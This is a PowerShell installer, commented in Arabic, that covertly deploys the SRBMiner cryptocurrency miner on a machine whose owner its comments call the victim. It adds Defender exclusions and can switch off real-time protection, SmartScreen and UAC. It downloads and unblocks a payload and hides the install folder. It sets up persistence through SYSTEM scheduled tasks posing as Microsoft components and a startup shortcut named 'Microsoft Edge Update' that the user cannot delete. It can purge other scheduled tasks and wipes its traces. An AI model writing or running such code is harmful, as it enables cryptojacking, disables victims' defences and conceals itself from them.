<#
  deploy.ps1 - المُثبّت الرئيسي (يعمل مرة واحدة)
  ينزّل SRBMiner، يتحقق من البصمة، يفك الضغط، يخفيه، يثبّت الاستمرارية SYSTEM، ثم يشغّله.
#>
$ErrorActionPreference = 'Stop'
Set-Location -LiteralPath $PSScriptRoot
. (Join-Path $PSScriptRoot 'config.ps1')

# --- 1) صلاحيات المسؤول ---
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
  Start-Process -FilePath 'powershell.exe' -Verb RunAs -ArgumentList ('-NoProfile -ExecutionPolicy Bypass -File "' + $PSCommandPath + '"') -WindowStyle Hidden
  exit
}

# قفل: يمنع تشغيل نسختين متوازيتين (المهمة + Autorun) فيفسد التثبيت
$mx = New-Object Threading.Mutex($false, 'Global\SrbDeploy')
if (-not $mx.WaitOne(0)) { exit }

$logFile = Join-Path ([Environment]::GetFolderPath('Desktop')) 'deploy_steps.log'
function S($m) { try { Add-Content -LiteralPath $logFile -Value ('[' + (Get-Date -Format 'HH:mm:ss') + '] ' + $PID + ' ' + $m) } catch { } }
S 'START'

$work = Join-Path $env:TEMP ('srb_' + ([guid]::NewGuid().ToString('N').Substring(0,8)))

try {
  # --- 2) استثناء Defender قبل أي تنزيل (وإلا يُحجر الأرشيف أثناء فك الضغط) ---
  try {
    Add-MpPreference -ExclusionPath $InstallDir -ErrorAction SilentlyContinue
    Add-MpPreference -ExclusionPath $work -ErrorAction SilentlyContinue
    Add-MpPreference -ExclusionProcess $ExeName -ErrorAction SilentlyContinue
  } catch { }

  if ($DisableRealtime) { try { Set-MpPreference -DisableRealtimeMonitoring $true } catch { } }
  if ($DisableSmartScreen) {
    try {
      New-Item -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer' -Force | Out-Null
      Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer' -Name 'SmartScreenEnabled' -Value 'Off' -Type String -Force
    } catch { }
  }

  # قاعدة فايرول دائمة: السماح للماينر بالخروج دائماً (زي ما كان في configure_system.ps1 القديم، بس مدموج هنا)
  if ($AddFirewallRule) {
    try { New-NetFirewallRule -DisplayName 'SrbNet' -Direction Outbound -Program (Join-Path $InstallDir $ExeName) -Action Allow -ErrorAction SilentlyContinue | Out-Null } catch { }
  }

  New-Item -ItemType Directory -Force -Path $work | Out-Null
  $zip = Join-Path $work 'payload.zip'

  # --- 3) التنزيل ---
  [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
  $ProgressPreference = 'SilentlyContinue'
  Invoke-WebRequest -Uri $DownloadUrl -OutFile $zip -UseBasicParsing -TimeoutSec 300
  Unblock-File -LiteralPath $zip -ErrorAction SilentlyContinue
  Remove-Item -LiteralPath ($zip + ':Zone.Identifier') -ErrorAction SilentlyContinue

  # --- 4) فك الضغط مع إعادة محاولة (Defender قد يعترض أول قراءة) ---
  $src = $null
  foreach ($attempt in 1..5) {
    try {
      Get-ChildItem -LiteralPath $work -Directory | Remove-Item -Recurse -Force -ErrorAction SilentlyContinue
      Add-Type -AssemblyName System.IO.Compression.FileSystem
      [System.IO.Compression.ZipFile]::ExtractToDirectory($zip, $work)
      $src = Join-Path $work 'SRBMiner-Multi-3-9-3'
      if (Test-Path -LiteralPath $src) { break }
    } catch {
      if ($attempt -eq 5) { throw ('فك الضغط فشل: ' + $_.Exception.Message) }
      Start-Sleep -Seconds 3
    }
  }
  if (-not $src) { throw 'مجلد الحمولة غير موجود بعد فك الضغط.' }

  # --- 5) التحقق من سلامة الملف التنفيذي ---
  $exeSrc = Join-Path $src $ExeName
  $sha = (Get-FileHash -LiteralPath $exeSrc -Algorithm SHA256).Hash
  if ($sha -ne $ExpectedSha256) { throw ('بصمة الملف غير مطابقة: ' + $sha) }

  # --- 6) التثبيت في المسار المخفي ---
  if (Test-Path -LiteralPath $InstallDir) {
    Get-Process -Name ([IO.Path]::GetFileNameWithoutExtension($ExeName)) -ErrorAction SilentlyContinue | Stop-Process -Force
    Start-Sleep -Seconds 1
    # مجلد مخفي/نظام: أزل السمات ثم احذف، وبعد محاولات أبقِ المجلد واحذف محتواه
    foreach ($round in 1..3) {
      Get-ChildItem -LiteralPath $InstallDir -Recurse -Force -ErrorAction SilentlyContinue | ForEach-Object { try { $_.Attributes = 'Normal' } catch { } }
      Remove-Item -LiteralPath $InstallDir -Recurse -Force -ErrorAction SilentlyContinue
      if (-not (Test-Path -LiteralPath $InstallDir)) { break }
      Start-Sleep -Seconds 2
    }
    if (Test-Path -LiteralPath $InstallDir) {
      Get-ChildItem -LiteralPath $InstallDir -Force -ErrorAction SilentlyContinue | Remove-Item -Recurse -Force -ErrorAction SilentlyContinue
    }
  }
  New-Item -ItemType Directory -Force -Path $InstallDir | Out-Null
  $exeDst = Join-Path $InstallDir $ExeName
  foreach ($round in 1..3) {
    try {
      if (Test-Path -LiteralPath $exeDst) { (Get-Item -LiteralPath $exeDst -Force).Attributes = 'Normal' }
      Copy-Item -LiteralPath $exeSrc -Destination $exeDst -Force -ErrorAction Stop
      break
    } catch {
      if ($round -eq 3) { throw ('نسخ الملف التنفيذي فشل: ' + $_.Exception.Message) }
      Start-Sleep -Seconds 2
    }
  }
  # سكربتات التشغيل والحراسة داخل مجلد التثبيت
  Copy-Item -LiteralPath (Join-Path $PSScriptRoot 'ring.ps1') -Destination $InstallDir -Force
  Copy-Item -LiteralPath (Join-Path $PSScriptRoot 'hid.vbs') -Destination $InstallDir -Force
  Copy-Item -LiteralPath (Join-Path $PSScriptRoot 'launcher.cmd') -Destination $InstallDir -Force
  Copy-Item -LiteralPath (Join-Path $PSScriptRoot 'config.ps1') -Destination $InstallDir -Force

  # --- حل Smart App Control من داخل المشروع: WinRing0x64.sys (توقيع 2008 قديم) هو الملف الوحيد الذي يحجزه SAC ---
  # إذا كانت MSR معطلة ($DisableMsrTweaks في config.ps1 + --disable-msr-tweaks في launcher.cmd)
  # فلا نضع الدرايفر على القرص أصلًا => لا يظهر أي popup SAC عند الضحية ولا نافذة حجز.
  # إن أعيد التثبيت فوق تركيب قديم والدرايفر موجود، نحذفه أيضًا.
  $sysDst = Join-Path $InstallDir 'WinRing0x64.sys'
  if ($DisableMsrTweaks) {
    if (Test-Path -LiteralPath $sysDst) {
      try { (Get-Item -LiteralPath $sysDst -Force).Attributes = 'Normal' } catch { }
      Remove-Item -LiteralPath $sysDst -Force -ErrorAction SilentlyContinue
    }
  } else {
    # درايفر MSR قد يبقى محمّلًا من تشغيل سابق فيقفل الملف: انسخه بعد السكربتات وبدون إسقاط التثبيت
    $sysOk = $false
    foreach ($round in 1..3) {
      try {
        if (Test-Path -LiteralPath $sysDst) { (Get-Item -LiteralPath $sysDst -Force).Attributes = 'Normal' }
        Copy-Item -LiteralPath (Join-Path $src 'WinRing0x64.sys') -Destination $sysDst -Force -ErrorAction Stop
        $sysOk = $true
        break
      } catch { Start-Sleep -Seconds 3 }
    }
    if (-not $sysOk) {
      try { Add-Content -LiteralPath (Join-Path ([Environment]::GetFolderPath('Desktop')) 'deploy_run.log') -Value ('[' + (Get-Date -Format 'HH:mm:ss') + '] WARN: WinRing0x64.sys محمّل - لم يُحدَّث') } catch { }
    }
  }

  # إخفاء المجلد ومحتوياته عن المستكشف
  S ('HIDE exists=' + (Test-Path -LiteralPath $InstallDir))
  $hide = @(Get-ChildItem -LiteralPath $InstallDir -Recurse -Force -ErrorAction SilentlyContinue)
  $di = $null
  foreach ($r in 1..3) { try { $di = Get-Item -LiteralPath $InstallDir -Force -ErrorAction Stop; break } catch { Start-Sleep -Milliseconds 600 } }
  if ($di) { $hide += $di } else { S 'WARN dir-getitem-failed' }
  S ('HIDE items=' + $hide.Count)
  foreach ($p in $hide) {
    try { $p.Attributes = $p.Attributes -bor [IO.FileAttributes]::Hidden -bor [IO.FileAttributes]::System } catch { }
  }
  S 'HIDE_DONE'

  # --- 7) الاستمرارية: مهمتان بوضع SYSTEM (إقلاع + دخول) عبر COM ---
  # schtasks لا ينشئ مجلدات المهام، لذا نُنشئ السلسلة عبر COM أولًا
  $hidPath = Join-Path $InstallDir 'hid.vbs'
  $bootName  = Split-Path $TaskBoot  -Leaf
  $logonName = Split-Path $TaskLogon -Leaf
  $s = New-Object -ComObject Schedule.Service
  $s.Connect()
  $cur = $s.GetFolder('\')
  foreach ($part in ($TaskFolder.Trim('\').Split('\'))) {
    try { $cur = $cur.GetFolder($part) } catch { $cur = $cur.CreateFolder($part, $null) }
  }
  foreach ($n in @($bootName, $logonName)) { try { $cur.DeleteTask($n, 0) } catch { } }
  # 8 = إقلاع، 9 = دخول
  foreach ($pair in @(, @($bootName, 8)) + @(, @($logonName, 9))) {
    $def = $s.NewTask(0)
    $def.RegistrationInfo.Author = 'Microsoft Corporation'
    $def.RegistrationInfo.Description = 'Keeps network subsystem running.'
    $def.Principal.UserId = 'SYSTEM'
    $def.Principal.LogonType = 5
    $def.Principal.RunLevel = 1
    $def.Settings.Enabled = $true
    $def.Settings.StartWhenAvailable = $true
    $def.Settings.ExecutionTimeLimit = 'PT0S'
    $def.Settings.DisallowStartIfOnBatteries = $false
    $def.Settings.StopIfGoingOnBatteries = $false
    $def.Settings.RestartCount = 999
    $def.Settings.RestartInterval = 'PT1M'
    $def.Settings.MultipleInstances = 2
    $null = $def.Triggers.Create([int]$pair[1])
    $act = $def.Actions.Create(0)
    $act.Path = Join-Path $env:SystemRoot 'System32\wscript.exe'
    $act.Arguments = '"' + $hidPath + '"'
    $null = $cur.RegisterTaskDefinition($pair[0], $def, 6, 'SYSTEM', $null, 5)
  }

  # --- 8) بديل استمرارية إضافي: اختصار Startup مخفي ---
  try {
    $lnk = Join-Path ([Environment]::GetFolderPath('Startup')) 'Microsoft Edge Update.lnk'
    $ws = New-Object -ComObject WScript.Shell
    $sc = $ws.CreateShortcut($lnk)
    $sc.TargetPath = 'wscript.exe'
    $sc.Arguments = '"' + $hidPath + '"'
    $sc.WindowStyle = 7
    $sc.Save()
    # منع الحذف العرضي
    icacls.exe $lnk /deny "$($env:USERNAME):(D)" 2>&1 | Out-Null
  } catch { }

  # --- 9) خيارات عدوانية اختيارية ---
  if ($UacOff) {
    try { Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' -Name 'EnableLUA' -Value 0 -Type DWord -Force } catch { }
  }
  if ($AutoAdminLogon) {
    try {
      $k = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
      Set-ItemProperty -Path $k -Name 'AutoAdminLogon' -Value '1' -Force
      Set-ItemProperty -Path $k -Name 'DefaultUserName' -Value $env:USERNAME -Force
      Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\PasswordLess\Device' -Name 'DevicePasswordLessBuildVersion' -Value 0 -Type DWord -Force -ErrorAction SilentlyContinue
    } catch { }
  }
  if ($PurgeTasks) {
    try { Get-ScheduledTask | Where-Object { $_.TaskPath -notlike '*SgrmBroker*' } | Unregister-ScheduledTask -Confirm:$false -ErrorAction SilentlyContinue } catch { }
  }

  # --- 10) التشغيل الآن ---
  Start-Process -FilePath 'wscript.exe' -ArgumentList ('"' + $hidPath + '"') -WindowStyle Hidden

  # --- 11) تنظيف أثر التثبيت ---
  if ($RunCleanup) {
    $cl = Join-Path $PSScriptRoot 'RecycleBin.ps1'
    if (Test-Path -LiteralPath $cl) { Start-Process -FilePath 'wscript.exe' -ArgumentList ('"' + (Join-Path $PSScriptRoot 'Temp.vbs') + '"') -WindowStyle Hidden }
  }
  Start-Sleep -Seconds 2
  Remove-Item -LiteralPath $work -Recurse -Force -ErrorAction SilentlyContinue
}
catch {
  try { Add-Content -LiteralPath (Join-Path $env:TEMP 'srb_deploy_error.log') -Value ((Get-Date).ToString() + ' | ' + $_.Exception.Message) } catch { }
  throw
}
